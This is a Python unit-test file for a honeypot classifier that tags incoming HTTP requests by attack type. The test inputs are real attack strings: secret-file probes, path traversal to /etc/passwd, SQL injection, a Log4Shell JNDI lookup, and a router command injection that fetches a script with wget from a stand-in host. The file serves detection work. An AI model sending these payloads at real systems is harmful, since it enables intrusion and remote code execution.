import unittest

from honeylure.classify import classify


class ClassifyTests(unittest.TestCase):
    def tags(self, target, body="", ua="Mozilla/5.0", method="GET", headers=None):
        return classify(method, target, body, ua, headers)

    def test_git_and_env_hunting(self):
        self.assertIn("secret_hunting", self.tags("/.git/config"))
        self.assertIn("secret_hunting", self.tags("/.env"))
        self.assertIn("secret_hunting", self.tags("/backup.sql"))

    def test_double_encoded_traversal(self):
        t = self.tags("/static/%252e%252e/%252e%252e/etc/passwd")
        self.assertIn("path_traversal", t)
        self.assertIn("lfi", t)

    def test_sqli(self):
        self.assertIn("sqli", self.tags("/item?id=1%20UNION%20SELECT%20username,password%20FROM%20users"))
        self.assertIn("sqli", self.tags("/login", body="user=admin' OR '1'='1&pass=x", method="POST"))

    def test_log4shell_in_header(self):
        t = self.tags("/", headers={"x-api-version": "${jndi:ldap://203.0.113.5/a}"})
        self.assertIn("log4shell", t)

    def test_cmd_injection_iot(self):
        t = self.tags("/cgi-bin/luci/;stok=/locale?form=country&country=$(wget%20http://x/a.sh)")
        self.assertIn("cmd_injection", t)
        self.assertIn("iot_exploit", t)

    def test_scanner_ua_and_missing_ua(self):
        self.assertIn("scanner_ua", self.tags("/", ua="Mozilla/5.0 zgrab/0.x"))
        self.assertIn("no_user_agent", self.tags("/", ua=None))

    def test_benign_root_is_quiet(self):
        self.assertEqual(self.tags("/"), [])

    def test_proxy_and_method(self):
        t = self.tags("http://example.com/", method="CONNECT")
        self.assertIn("proxy_probe", t)
        self.assertIn("unusual_method", t)


if __name__ == "__main__":
    unittest.main()
